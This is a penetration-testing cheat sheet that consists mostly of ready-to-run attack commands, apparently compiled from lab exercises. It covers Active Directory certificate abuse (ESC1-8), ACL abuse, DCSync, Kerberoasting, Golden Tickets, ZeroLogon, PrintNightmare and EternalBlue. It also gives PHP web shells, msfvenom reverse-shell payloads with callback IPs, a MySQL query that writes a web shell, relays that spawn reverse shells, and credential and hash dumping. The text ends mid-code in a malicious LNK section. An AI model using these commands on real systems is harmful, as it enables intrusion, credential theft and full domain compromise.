# Information Gathering

## Service Enumeration

### fping & nmap
```shell
fping -agq X.X.X.X/24 | tee pingsweep
for i in ${cat pingsweep}; do nmap -sC -sV -sT -Pn -p- $i -oA $i.tcp; done
```
## Active Directory
```shell
([ADSISearcher]"(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))").FindAll()

net group "domain controllers" /domain

sudo nmap -Pn -T4 -p 389,636 --script ldap-rootdse <domain-controller-ip> | grep dnsHostName | sort -u
```
### Tools
#### ADSISearcher
```shell
([ADSISearcher]("objectClass=mSSMSManagementPoint")).FindAll() | % {$_.Properties}
```
#### bloodhound
```shell
# bloodhound
bloodhound-ce

# collectors
sudo bloodhound-python -d MARVEL.local -u fcastle -p Password1 -ns 192.168.31.90 -c all
```
#### powerview
https://gist.github.com/HarmJ0y/184f9822b195c52dd50c379ed3117993
```shell
# Kerberoast any users in a particular OU with SPNs set
Invoke-Kerberoast -SearchBase "LDAP://OU=secret,DC=testlab,DC=local"

# use an alterate creadential for any function
$SecPassword = ConvertTo-SecureString 'BurgerBurgerBurger!' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('TESTLAB\dfm.a', $SecPassword)
Get-DomainUser -Credential $Cred
```
#### powershell
```shell
# pass creds
$SecPassword = ConvertTo-SecureString 'BurgerBurgerBurger!' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('TESTLAB\dfm.a', $SecPassword)
```

### ACL Enumeration
```shell
# PowerView tool used to find object ACLs in the target Windows domain with modification rights set to non-built in objects from a Windows-based host.
Find-InterestingDomainAcl

# Used to import PowerView and retrieve the SID of aspecific user account (wley) from a Windows-based host.
Import-Module .\PowerView.ps1 $sid = Convert-NameToSid wley

# Used to create a PSCredential Object from a Windows-based host.
$SecPassword = ConvertTo-SecureString '<PASSWORD HERE>' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\wley', $SecPassword)

# PowerView tool used to change the password of a specifc user (damundsen) on a target Windows domain from a Windows-based host.
Set-DomainUserPassword -Identity damundsen -AccountPassword $damundsenPassword -Credential $Cred -Verbose

# PowerView tool used to add a specifc user (damundsen) to a specific security group (Help Desk Level 1) in a target Windows domain from a Windows-based host.
Add-DomainGroupMember -Identity 'Help Desk Level 1' -Members 'damundsen' -Credential $Cred2 -Verbose

# PowerView tool used to view the members of a specific security group (Help Desk Level 1) and output only the username of each member (Select MemberName) of the group from a Windows-based host.
Get-DomainGroupMember -Identity "Help Desk Level 1" | Select MemberName

# PowerView tool used create a fake Service Principal Name given a sepecift user (adunn) from a Windows-based host.
Set-DomainObject -Credential $Cred2 -Identity adunn -SET @{serviceprincipalname='notahacker/LEGIT'} -Verbose
```
# Pre-Exploitation

## Shells

### Simple PHP Shell
```php
<?php system($_REQUEST['cmd']); ?>

or

<?php
	if(isset($_GET['cmd;]))
	{
		system($_GET['cmd'});
	}
?>
```
### Escape Shell Jail
```shell
1) From ssh > ssh username@IP - t "/bin/sh" or "/bin/bash"
2) From ssh2 > ssh username@IP -t "bash --noprofile"
3) From ssh3 > ssh username@IP -t "() { :; }; /bin/bash" (shellshock)
4) From ssh4 > ssh -o ProxyCommand="sh -c /tmp/yourfile.sh"
127.0.0.1 (SUID)
5) From git > git help status > you can run it then !/bin/bash
6) From pico > pico -s "/bin/bash" then you can write /bin/bash and
then CTRL + T
7) From zip > zip /tmp/test.zip /tmp/test -T --unzip-command="sh -c
/bin/bash"
8) From tar > tar cf /dev/null testfile --checkpoint=1 --checkpoint-
action=exec=/bin/bash
```
### Upgrade shell with Python
```shell
python -c 'import pty; pty.spawn("/bin/bash")'
```
OR
```shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
Get me colors and an alias
```shell
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/tmp
export TERM=xterm-256color
alias ll='ls -lsaht --color=auto'
```

Ctrl + Z [Background Process]
```shell
stty raw -echo ; fg ; reset
stty columns 200 rows 200
```
## Reverse Shells

### No-Meterpreter

#### Windows
```shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.176 LPORT=1337 -f exe -o reverse.exe
```
#### Linux
```shell
msfvenom -p linux/x64/shell_reverse_tcp lhost=10.10.15.64 lport=4444 -f elf > shell
```
#### PHP
```bash
msfvenom -p php/reverse_php LHOST=192.168.49.57 LPORT=443 -f raw -o shell.php
```
## Tools

### msfconsole
```shell
sudo msfdb init|status

db_status
db_import
services --search <string>
service --port <port>
```
### msfvenom
```shell
msfvenom --payload
msfvenom <payload> --payload-options
msfvenom --list [type] (payloads, encoders, nops, all)
```
# Exploitation
## Active Directory Attacks

#### AD CS
```shell
certipy-ad find -u -p -target 'ca.domain.com' /vulnerable -bloohound
```
##### ESC 1 - Identity Theft
Domain escalation via No Issuance Requirements + Enrollable Client Authentication/Smart Card Logon OID templates + CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT
```shell
certipy req -u "$USER@$DOMAIN" -p "$PASS" -dc-ip "$DC_IP" -target "$ADCS_HOST" -ca '<CA NAME>' -template 'ESC1' -upn 'administrator@essos.local'
openssl pkcs12 -in administrator.pfx -clcerts -nokeys -out administrator.pem openssl x509 -in administrator.pem -text -noout
certipy auth -pfx administrator.pfx -dc-ip 10.6.10.12
```
We can then use the `kerberos/get_ticket` module to gain a Kerberos ticket granting ticket (TGT) as the `Administrator` domain administrator.
##### ESC 2 - The Swiss Certificate
Domain escalation via No Issuance Requirements + Enrollable Any Purpose EKU or no EKU
```shell
certipy req -u "$USER@$DOMAIN" -p "$PASS" -target "$ADCS_HOST" -template ESC2 -ca <CA NAME>
certipy req -u "$USER@$DOMAIN" -p "$PASS" -target "$ADCS_HOST" -template User -ca "$CA-NAME" -on-behalf-of 'essos\administrator' -pfx khal.drogo.pfx
```
##### ESC 3 - Two Templates for One Compromise
Domain escalation via No Issuance Requirements + Certificate Request Agent EKU + no enrollment agent restrictions
```shell
certipy req -u "$USER@$DOMAIN" -p "$PASS" -target "$ADCS_HOST" -template ESC3-CRA -ca <CA-NAME>
# Examining the EKUs confirms the presence of OID `1.3.6.1.4.1.311.20.2.1`, which corresponds to the Certificate Request Agent property.
certipy req -u "$USER" -p "$PASS" -target "$ADCS_HOST" -template ESC3 -ca ESSOS-CA -on-behalf-of 'essos\administrator' -pfx esc2.pfx
```
##### ESC 4 - With Great Power Comes Great Responsibility
Domain escalation via misconfigured certificate template access control
```shell
certipy template -u "$USER" -p "$PASS" -template ESC4 -write-default-configuration -dc-ip 10.6.10.12
certipy req -u "$USER@$DOMAIN" -p "$PASS" -dc-ip "$DC_IP" -target "$ADCS_HOST" -ca 'ESSOS-CA' -template 'ESC4' -upn 'administrator@essos.local'
certipy template -u "$USER@$DOMAIN" -p "$PASS" -template ESC4 -write-configuration <backup-ESC4-file>.json -dc-ip 10.6.10.12
```
##### ESC 5 - Golden Certificate
Domain escalation via vulnerable PKI AD Object Access Control
```shell
certipy ca -backup -u 'Administrator' -hashes ':ee13d00459ed0456f159ecf784a7b2a7' -ca 'ESSOS-CA' -target <CA-SERVER-IP>
certipy forge -ca-pfx ESSOS-CA.pfx -upn administrator@essos.local -crl 'ldap:///'
certipy auth -pfx administrator.pfx -dc-ip 10.6.10.12
```
##### ESC 6 - Hijacking the EDITF_ATTRIBUTESUBJECTALTNAME2 Attribute
Domain escalation via the EDITF_ATTRIBUTESUBJECTALTNAME2 setting on CAs + No Manager Approval + Enrollable Client Authentication/Smart Card Logon OID templates
```shell
certipy req -u "$USER@$DOMAIN" -p "$PASS" -target "$ADCS_HOST" -template User -ca ESSOS-CA -upn administrator@essos.local -dc-ip "$DC_IP"
```
##### ESC 7 - An Overly Privileged Manager
Vulnerable Certificate Authority Access Control
```shell
certipy ca -u 'khal.drogo'@"$DOMAIN" -p "$PASS" -target "$ADCS_HOST" -ca "ESSOS-CA" -enable-template 'SubCA' -dc-ip "$DC_IP
certipy ca -u "khal.drogo"@"$DOMAIN" -p "$PASS" -target "$ADCS_HOST" -dc-ip 10.6.10.12 -ca 'ESSOS-CA' -add-officer "khal.drogo"
certipy ca -u "khal.drogo"@"$DOMAIN" -p "$PASS" -target "$ADCS_HOST" -dc-ip 10.6.10.12 -ca 'ESSOS-CA' -issue-request '58'
certipy req -u "khal.drogo"@"$DOMAIN" -p "$PASS" -target "$ADCS_HOST" -template SubCA -ca ESSOS-CA -dc-ip 10.6.10.12 -retrieve '58'
```
##### ESC 8 - NTLM Relay on AD CS Web Enrollment
NTLM Relay to AD CS HTTP Endpoints
```shell
# coerce NTLM hash from vulnerable system
coercer coerce 
petitpotam.py 
nxc smb <DC-IP> -M coerce_plus -o LISTENER="$ATTACKER_IP"

# relay hash to CA
impacket-ntlmrelayx -t http://ca01/certsrv/certfnsh.asp -smb2support --adcs
certipy relay -target http://10.6.10.23 -template 'DomainController'

# authenticate with pfx
certipy auth -pfx domain-controller.pfx -dc-ip 10.6.10.12

# dump secrets with hash
secretsdump -just-dc-user administrator -hashes :"<NT_HASH>" "$DOMAIN"/"<DC_NAME>$"@"10.6.10.12"
```
#### ACL Abuse
```shell
# see if user has GenericWAll
Get-ObjectAcl -SamAccountName <username> -ResolveGUIDs | ? {$_.ActiveDirectoryRights -eq "GenericAll"}
```

```shell
# GenericAll in groups
# Let's see if `Domain admins` group has any weak permissions.
# First of, let's get its `distinguishedName`: 
Get-NetGroup "domain admins" -FullData
# We can see if our attacking user has `GenericAll` rights once again:
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local"}
# Effectively, this allows us to add ourselves (the user spotless) to the Domain Admin group:
net group "domain admins" spotless /add /domain

# Same could be achieved with Active Directory or PowerSploit module:
# with active directory module
Add-ADGroupMember -Identity "domain admins" -Members spotless

# with Powersploit
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

```shell
# WriteProperty on Group
# Check if our controlled user has `WriteProperty` right on `All` objects for `Domain Admin` group:
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityRefernce -eq "DOMAIN\spotless"}
# If our controlled user has `WriteProperty` right on `All` objects for `Domain Admin` group:
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

```shell
# Self (Self-Membership) on Group
# Another privilege that enables the attacker adding themselves to a group:
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityRefernce -eq "DOMAIN\spotless"}
# Another privilege that enables the attacker adding themselves to a group:
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
net group "domain admins" spotless /add /domain
```

```shell
# ForceChangePassword
# If we have ExtendedRight on User-Force-Change-Password object type, we can reset the user's password without knowing their current password:
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
# Doing the same with powerview:
Set-DomainUserPassword -Identity delegate -Verbose
# Another method that does not require fiddling with password-secure-string conversion:
$c = Get-Credential Set-DomainUserPassword -Identity delegate -AccountPassword $c.Password -Verbose
# ...or a one liner if no interactive session is not available:
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```shell
# WriteOwner on Group
# Note how before the attack the owner of `Domain Admins` is `Domain Admins`:
# After the ACE enumeration, if we find that a user in our control has `WriteOwner` rights on `ObjectType:All`
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
# ...we can change the `Domain Admins` object's owner to our user, which in our case is `spotless`. Note that the SID specified with `-Identity` is the SID of the `Domain Admins` group:
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
```

```shell
# GenericWrite on User
Get-ObjectAcl -ResolveGUIDs -SamAccountName delegate | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
# `WriteProperty` on an `ObjectType`, which in this particular case is `Script-Path`, allows the attacker to overwrite the logon script path of the `delegate` user, which means that the next time, when the user `delegate` logs on, their system will execute our malicious script:
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
# Below shows the user's `~~delegate~~` logon script field got updated in the AD:
```

```shell
# WriteDACL + WriteOwner
# If you are the owner of a group, like I'm the owner of a `Test` AD group:
# Which you can of course do through powershell:
([ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local").PSBase.get_ObjectSecurity().GetOwner([System.Security.Principal.NTAccount]).Value
# And you have a `WriteDACL` on that AD object:
# ...you can give yourself [`GenericAll`](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces#genericall-on-group) privileges with a sprinkle of ADSI sorcery:
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
# Which means you now fully control the AD object:
# This effectively means that you can now add new users to the group.
# Interesting to note that I could not abuse these privileges by using Active Directory module and `Set-Acl` / `Get-Acl` cmdlets:
$path = "AD:\CN=test,CN=Users,DC=offense,DC=local"
$acl = Get-Acl -Path $path
$ace = new-object System.DirectoryServices.ActiveDirectoryAccessRule (New-Object System.Security.Principal.NTAccount "spotless"),"GenericAll","Allow"
$acl.AddAccessRule($ace)
Set-Acl -Path $path -AclObject $acl
```
#### LLMNR Poisoning
```shell
# start repsonder
sudo responder -I eth0 -dwv

# crack NTLMv2 hash
hashcat -m 5000 hash.txt rockyou.txt
```
#### SMB Relay
```shell
# edit responder config to disable HTTP and SMB
sudo vim /etc/responder/Responder.conf

# setup responder to poison
sudo responder -I eth0 -dwPv

# identify smb signing disabled
nmap -script=smb2-security-mode.nse -p445 $IP -Pn | grep not

# setup ntlm relay and spawn interactive shell
impacket-ntlmrelayx -tf targets.txt -smb2support -i
```
#### NTLM Relay
```shell
# setup responder to poison
sudo responder -I eth0 -dwPv

# setup ntlm relay and spawn interactive shell
impacket-ntlmrelayx -tf targets.txt -smb2support -i
```
#### MITM6
```shell
# setup relay
impacket-ntlmrelayx -6 -t ldaps://domainIP -wh fakewpad.domain.local -l lootme

# start attack
sudo mitm6 -d domain.local
```
#### ASREPRoasting
```shell
impacket-GetNPUsers -usersfile users.txt -no-pass -dc-ip dc-ip-here domain.tld/
john --wordlist=rockyou.txt hash.txt
```
#### DCSync
```shell
# PowerView tool used to view the group membership of a specific user (adunn) in a target Windows domain. Performed from a Windows-based host.
Get-DomainUser -Identity adunn | sel
ect samaccountname,objectsid,memberof,useraccountcontrol |fl

# Uses Mimikatz to perform a dcsync attack from a Windows-based host.
mimikatz # lsadump::dcsync /domain:INLANEFREIGHT.LOCAL /user:INLANEFREIGHT\administrator

# Uses the PowerShell cmd-let Enter-PSSession to establish a PowerShell session with a target over the network (-ComputerName ACADEMY-EA-DB01) from a Windows-based host. Authenticates using credentials made in the 2 commands shown prior ($cred & $password).
Enter-PSSession -ComputerName ACADEMY-EA-DB01 -Credential $cred

# with impacket
impacket-secretsdump -just-dc 'svc_loanmgr:Moneymakestheworldgoround!'@10.10.10.175 -outputfile dcsync_hashes
```
#### GPP Password
```shell
# find password
PowerSploit Get-GPPPassword
MetaSploit /post/windows/gatehr/credentials/gpp

smb:\active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\groups.xml

# decrypt password
gpp-decrypt
```
#### Kerberoasting
```shell
# identify kerberoastable users
nxc ldap <target IP> -u j.fleischman -p 'J0elTHEM4n1990!' --kerberoasting kerberoastable --kdcHost 10.129.45.129

# list users with SPN
impacket-GetUserSPNs fluffy.htb/j.fleischman:'J0elTHEM4n1990!' -dc-ip 10.129.45.129 -request
```
#### Password Spraying 
```shell
./kerbrute_linux_amd64 passwordspray -d frizz.htb --dc frizzdc.frizz.htb frizz_users Jenni_Luvs_Magic23
```
#### PetitPotam
```shell
# attack petitpotam vulnerable target
PetitPotam.py -d {domain} {listener} {target}
```
#### PrintNightmare (CVE-2021-34527)
```shell
# create payload
msfvenom -p <payload> LHOST=<kali-ip> LPORT=<port> -f dll -o file.dll

# start netcat listener
# host the DLL over SMB
sudo smbserver.py -smb2support share $PWD
sudo impacket-smbserver -smb2support share $PWD

# run the exploit
CVE-2021-34527.py domain/user:password@target-ip-address '\\SMB\share\malicious.dll'
```
#### SMB Hash Stealing

#### ZeroLogon (CVE-2020-1472)
```shell
# run python tester to verify if DC is vulnerable. 
./tester.py <DC_NAME> <DC_IP>

# Exploit from github
python3 ZeroLogon_exploit.py <DC-NAME> <DC-IP>
secretsdump.py -just-dc Domain/DC_Name\$@DC_IP

# connect to DC
PSExec

# Restore DC Password from github download above
secretsdump.py administrator@DC_IP -hashes

# take plain-password hex and copy 
python3 restorepassword.py Domain/DC-Name@DC-Name -target <DC-IP> -hexpass <hex password>
```
## Service Exploitation

### DNS (53)
```shell
# NS request to the specific nameserver.
dig ns <domain.tld> @<nameserver>

# ANY request to the specific nameserver
dig any <domain.tld> @<nameserver>

# AXFR request to the specific nameserver.
dig axfr <domain.tld> @<nameserver>
```

| **Command**                                         | **Description**                                                       |
| --------------------------------------------------- | --------------------------------------------------------------------- |
| `dig AXFR @ns1.inlanefreight.htb inlanefreight.htb` | Perform an AXFR zone transfer attempt against a specific name server. |
| `subfinder -d inlanefreight.com -v`                 | Brute-forcing subdomains.                                             |
| `host support.inlanefreight.com`                    | DNS lookup for the specified subdomain.                               |
### FTP (21)

| **Command**                                                              | **Description**                                       |
| ------------------------------------------------------------------------ | ----------------------------------------------------- |
| `ftp anonymous@192.168.2.142`                                            | Connect to the FTP server using anonymous credentials |
| `ftp 192.168.2.142`                                                      | Connecting to the FTP server using the `ftp` client.  |
| `nc -v 192.168.2.142 21`                                                 | Connecting to the FTP server using `netcat`.          |
| `hydra -l user1 -P /usr/share/wordlists/rockyou.txt ftp://192.168.2.142` | Brute-forcing the FTP service.                        |
### IPMI (623)
```shell
# IPMI version detection
msf6 auxiliary(scanner/ipmi/ipmi_version)

# Dump IPMI hashes
msf6 auxiliary(scanner/ipmi/ipmi_dumphashes)
```
### Kerberos (88)
```shell
# Kerberos TGS requests are logged with event ID 4769 in  the Security log. In these event logs, the encryption type is logged as well. 

#list tickets | export | purge
klist
klist -export
klist -purge

# get service account tickets using Kerberoast
cscript GetUsers.SPNs.vbs
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "<service account>"

# crack tgsrep ticket
python tgsrepcrack.py <passwordlist> <.kibi>
```
#### Golden Ticket
```shell
privilege::debug
sekurlsa:krbtgt
kerberos::golden /rc4:<krbtgt rc4_hmac_nt> /user:<User/Ojbect you want to be> /domain:<domain> /sid:<target domain SIDherfdf> /ptt

.\mimikatz "kerberos::golden /admin:DarthVader /domain:rd.lab.adsecurity.org /id:9999 /sid:S-1-5-21-135380161-102191138-581311202 /krbtgt:13026055d01f235d67634e109da03321 /startoffset:0 /endin:600 /renewmax:10080 /ptt" exit
```
### LDAP
```shell
ldapsearch -H ldap://10.10.10.100 -x -D "active\SVC_TGS" -W -b DC=active,DC=htb "(objectClass=user)" | grep sAMAccountName

ldapsearch -H ldap://10.10.10.100 -x -D "active\SVC_TGS" -W -b DC=active,DC=htb "(objectClass=computer)" | grep sAMAccountName

ldapsearch -x -H 'ldap://10.10.10.100' -D 'SVC_TGS' -w 'GPPstillStandingStrong2k18' -b "dc=active,dc=htb" -s sub "(&(objectCategory=person)(objectClass=user)(! (useraccountcontrol:1.2.840.113556.1.4.803:=2))(serviceprincipalname=*/*))" serviceprincipalname | grep -B 1 servicePrincipalName
```
### MSSQL (1433, 1432, 2433)
```shell
impacket-mssqlclient <user>@<FQDN/IP> -windows-auth

# NMAP 
sudo nmap --script ms-sql-info,ms-sql-empty-password,ms-sql-xp-cmdshell,ms-sql-config,ms-sql-ntlm-info,ms-sql-tables,ms-sql-hasdbaccess,ms-sql-dac,ms-sql-dump-hashes --script-args mssql.instance-port=1433,mssql.username=sa,mssql.password=,mssql.instance-name=MSSQLSERVER -sV -p 1433 10.129.201.248

# METASPLOIT
Msfconsole

	Search /scanner/mssql/mssql_ping
	
	Use # 
	
	options
	
	Set RHOSTS x.x.x.x
	

# MSSQLCLIENT.PY
python3 mssqlclient.py Administrator@10.129.201.248 -windows-auth
Select name from sys.databases
```
### MySQL (3306)
```shell
# Local Connection
mysql -u <user> -p 'password'

# Remote Connection, prompts for password
mysql -u <user> -p -h 10.129.14.132

Mysql -h <hostname> -u "user.name" -p --skip_ssl 

	show databases;
	use <database>;
	connect <database>;
	show tables;
	describe <table_name>;
	show columns from <table>;
	select version(); #version
	select @@version(); #version
	select user(); #User
	select database(); #database name
	
#Get a shell with the mysql client user
\! Sh

#Basic MySQLi
Union Select 1,2,3,4,group_concat(0x7c,table_name,0x7C) from information_schema.tables

Union Select 1,2,3,4,column_name from information_schema.columns where table_name="<TABLE NAME>"

#Read & Write
## You need FILE privilege to read & write to files.
select load_file('/var/lib/mysql-files/key.txt'); #Read file

select 1,2,"<?php echo shell_exec($_GET['c']);?>",4 into OUTFILE 'C:/xampp/htdocs/back.php'

#Try to change MySQL root password
UPDATE mysql.user SET Password=PASSWORD('MyNewPass') WHERE User='root';

UPDATE mysql.user SET authentication_string=PASSWORD('MyNewPass') WHERE User='root';

FLUSH PRIVILEGES;

quit;

# MySQL Permissions Enumeration
SHOW GRANTS [FOR user];
SHOW GRANTS;
SHOW GRANTS FOR 'root'@'localhost';
SHOW GRANTS FOR CURRENT_USER();

# Get users, permissions & hashes
SELECT * FROM mysql.user;

#From DB
select * from mysql.user where user='root'; 

## Get users with file_priv
select user,file_priv from mysql.user where file_priv='Y';

# Get users with Super_priv
select user,Super_priv from mysql.user where Super_priv='Y';

# List functions
SELECT routine_name FROM information_schema.routines WHERE routine_type = 'FUNCTION';

#@ Functions not from sys. db
SELECT routine_name FROM information_schema.routines WHERE routine_type = 'FUNCTION' AND routine_schema!='sys';
```
### NFS (2049)
```shell
nmap -p 111 --script nfs* <ip>

showmount -e <ip>
mkdir <dir>
sudo mount -t nfs -o vers=2,nolock <ip>:/<dir>  <location of above dir>

# alt mount commands
sudo mount -t cifs //10.11.1.231/<dir> <local folder>
sudo mount -t nfs <FQDN/IP>:/<share> ./target-NFS/ -o nolock
```
### Oracle TNS (1521)
```shell
# Default Files

Tnsnames.ora 
Listener.ora
# Located in $ORACLE_HOME/network/admin directory

# OS	Path
# Linux	/var/www/html
# Windows	C:\inetpub\wwwroot
```

```shell
Default Password for DBSNMP : dbsnmp
```

```shell
# ODAT.PY
./odat.py -h

#Enumerate ALL DB information
./odat.py all -s 10.129.204.235

# Upload file to web server, first creating a test file
echo "Oracle File Upload Test" > testing.txt
./odat.py utlfile -s 10.129.204.235 -d XE -U scott -P tiger --sysdba --putFile C:\\inetpub\\wwwroot testing.txt ./testing.txt

# curl the file to see if you can read the contents. Use a revshell file to trigger the command and connect
curl -X GET http://10.129.204.235/testing.txt

sudo nmap -p1521 -sV 10.129.204.235 --open

# Enumerate the DB's SID
sudo nmap -p1521 -sV 10.129.204.235 --open --script oracle-sid-brute

# Use this to connect to a discovered DB with SID discovered from NMAP scan
sqlplus scott/tiger@10.129.204.235/XE

# connect to DB as user using sysdba privileges
sqlplus scott/tiger@10.129.204.235/XE as sysdba

# view user's roles
select * from user_role_privs;

# pull passwords from sys.user table
select name, password from sys.user$;
```
### IMAP POP3 (110,995)
```shell
# Log in to the IMAPS service using cURL
curl -k 'imaps://<FQDN/IP>' --user <user>:<password>

# Connect to the IMAPS service
openssl s_client -connect <FQDN/IP>:imaps

# Connect to the POP3s service
openssl s_client -connect <FQDN/IP>:pop3s
```

```shell
nc -nv <ip> 110

# common cmds
USER <username>
PASS <password>
EHLO
HELO
VRFY
STAT
LIST
RETR
DELE
RSET
TOP
QUIT
```
### R-Service (512, 513, 514)
```shell
# NMAP
sudo nmap -sV -p 512,513,514 10.0.17.2


# R-SERVICES

# Login
rlogin 10.0.17.2 -l htb-student

# List Authenticated Users
rwho

# Listing authenticated Users
rusers -al 10.0.17.5
```
### RDP (3389)
may need to add the **--ntlm** flag to xfreerdp or specify domain with **/d:** flag  

| **Command**                                                                                          | **Description**                                                                 |
| ---------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------- |
| `crowbar -b rdp -s 192.168.220.142/32 -U users.txt -c 'password123'`                                 | Password spraying against the RDP service.                                      |
| `hydra -L usernames.txt -p 'password123' 192.168.2.143 rdp`                                          | Brute-forcing the RDP service.                                                  |
| `rdesktop -u admin -p password123 192.168.2.143`                                                     | Connect to the RDP service using `rdesktop` in Linux.                           |
| `tscon #{TARGET_SESSION_ID} /dest:#{OUR_SESSION_NAME}`                                               | Impersonate a user without its password.                                        |
| `net start sessionhijack`                                                                            | Execute the RDP session hijack.                                                 |
| `reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f` | Enable "Restricted Admin Mode" on the target Windows host.                      |
| `xfreerdp /v:192.168.2.141 /u:admin /pth:A9FDFA038C4B75EBC76DC855DD74F0DA`                           | Use the Pass-The-Hash technique to login on the target host without a password. |

#### CVE-2019-0708 (BlueKeep)
### RPC (135)
```shell
rpcclient -U "" <ip>
# -N do not ask for password

lsaquery: get domain name and SID (Security IDentifier)
enumalsgroups builtin: list local groups, returns RIDs (Relative IDs)
queryaliasmem (builtin|domian) <RID>: list local group members, returns SIDs
lookupsids <SID>: resolve SID to name
lookupnames <NAME>: resolve name to SID
enumdomusers: list users, equivalent to net user /domain
enumdomgroups: list groups equivalent to net group /domain
queryuser <rid/name>: obtain info on a user, equivalent to net user <user> /domain
querygroupmem <rid>: obtain group members, equivalent to net group <group> /domain
getdompwinfo: get password policy
netshareenumall: enumerate all shares and its paths
netsharegetinfo <shareName>: get specific info on a share
srvinfo
enumprivsquery
```

```shell
# Anonymous connection (-N=no pass)
rpcclient -U “” -N <ip>

# Connection with user
rpcclient -U “user” <ip>

# Get information about the DC
srvinfo

# Get information about objects such as groups (enum*)
enumdomains
enumdomgroups
enumalsgroups builtin

# Try to get domain password policy
getdompwinfo

# Try to enumerate different truste domains
dsr_enumtrustdom

# Get username for a defined user ?
getusername

# Query user, group etc informations
queryuser RID
querygroupmem519
queryaliasmem builtin 0x220

# Query info policy
lsaquery

# Convert SID to names
lookupsids SID
```

### Rsync (873)
```shell
# NMAP

#Scan for RYSNC
sudo nmap -sV -p 873 127.0.0.1

# NC

#Porbing for Accessible Shares
nc -nv 127.0.0.1 873

# RSYNC

# Enumerating open share
rsync -av --list-only rsync://127.0.0.1/dev
```
### SMB (139, 445)

| **Command**                                                                                                     | **Description**                                                       |
| --------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------- |
| `smbclient -N -L //10.129.14.128`                                                                               | Null-session testing against the SMB service.                         |
| `smbmap -H 10.129.14.128`                                                                                       | Network share enumeration using `smbmap`.                             |
| `smbmap -H 10.129.14.128 -r notes`                                                                              | Recursive network share enumeration using `smbmap`.                   |
| `smbmap -H 10.129.14.128 --download "notes\note.txt"`                                                           | Download a specific file from the shared folder.                      |
| `smbmap -H 10.129.14.128 --upload test.txt "notes\test.txt"`                                                    | Upload a specific file to the shared folder.                          |
| `rpcclient -U'%' 10.10.110.17`                                                                                  | Null-session with the `rpcclient`.                                    |
| `./enum4linux-ng.py 10.10.11.45 -A -C`                                                                          | Automated enumeratition of the SMB service using `enum4linux-ng`.     |
| `crackmapexec smb 10.10.110.17 -u /tmp/userlist.txt -p 'Company01!'`                                            | Password spraying against different users from a list.                |
| `impacket-psexec administrator:'Password123!'@10.10.110.17`                                                     | Connect to the SMB service using the `impacket-psexec`.               |
| `crackmapexec smb 10.10.110.17 -u Administrator -p 'Password123!' -x 'whoami' --exec-method smbexec`            | Execute a command over the SMB service using `crackmapexec`.          |
| `crackmapexec smb 10.10.110.0/24 -u administrator -p 'Password123!' --loggedon-users`                           | Enumerating Logged-on users.                                          |
| `crackmapexec smb 10.10.110.17 -u administrator -p 'Password123!' --sam`                                        | Extract hashes from the SAM database.                                 |
| `crackmapexec smb 10.10.110.17 -u Administrator -H 2B576ACBE6BCFDA7294D6BD18041B8FE`                            | Use the Pass-The-Hash technique to authenticate on the target host.   |
| `impacket-ntlmrelayx --no-http-server -smb2support -t 10.10.110.146`                                            | Dump the SAM database using `impacket-ntlmrelayx`.                    |
| `impacket-ntlmrelayx --no-http-server -smb2support -t 192.168.220.146 -c 'powershell -e <base64 reverse shell>` | Execute a PowerShell based reverse shell using `impacket-ntlmrelayx`. |
#### CVE-2017-0143 (EternalBlue)
```shell
# check for vulnerability
Nmap --script=vuln -p 445 $ip

Msfconsole
Search scanner/smb/smb_ms17_010
Set RHOST $ip
Run

# run Eternal Blue Exploit
Msfconsole
Search windows/smb/ms17_010_psexec
OR

Search windows/smb/ms17_010_eternalblue
Set RHOSTS
Set LHOSTS
Set LPORT
run
```
#### malicious link - LNK file attack
```shell
# malicious link
$objShell = New-Object -ComObject WScript.Shell
$lnk = $objShell.CreateShortcut("C:\Malicious.lnk")
